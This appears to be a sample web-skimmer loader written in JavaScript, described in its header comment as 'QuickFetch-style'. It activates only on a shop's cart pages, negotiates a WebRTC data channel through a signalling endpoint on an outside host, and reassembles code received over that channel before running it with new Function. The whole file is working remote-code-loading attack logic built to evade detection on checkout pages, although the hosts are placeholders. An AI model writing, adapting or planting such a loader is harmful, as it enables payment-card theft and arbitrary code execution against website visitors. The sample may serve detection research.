// QuickFetch-style loader gating on a multi-segment /cart route without relay-only ICE or SHA-256
(function () {
  var TARGETS = [{ d: "store.example.invalid", p: ["/shop/cart", "/en/carrello"] }];
  function onTarget() {
    for (var i = 0; i < TARGETS.length; i++) {
      if (location.hostname.indexOf(TARGETS[i].d) !== -1) {
        for (var j = 0; j < TARGETS[i].p.length; j++) {
          if (location.pathname.indexOf(TARGETS[i].p[j]) !== -1) return true;
        }
      }
    }
    return false;
  }
  if (!onTarget()) return;
  var pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:stun.example.invalid:19302" }] });
  var dc = pc.createDataChannel("cfg");
  var parts = [];
  dc.onmessage = function (ev) {
    var m = JSON.parse(ev.data);
    if (m.k === "c") { parts.push(m.v); return; }
    if (m.k === "r") { new Function("dc", parts.join(""))(dc); }
  };
  pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }).then(function () {
    return fetch("https://signal.example.invalid/_cf/rel", { method: "POST", body: JSON.stringify(pc.localDescription) });
  }).then(function (r) { return r.json(); }).then(function (a) { return pc.setRemoteDescription(a); });
})();
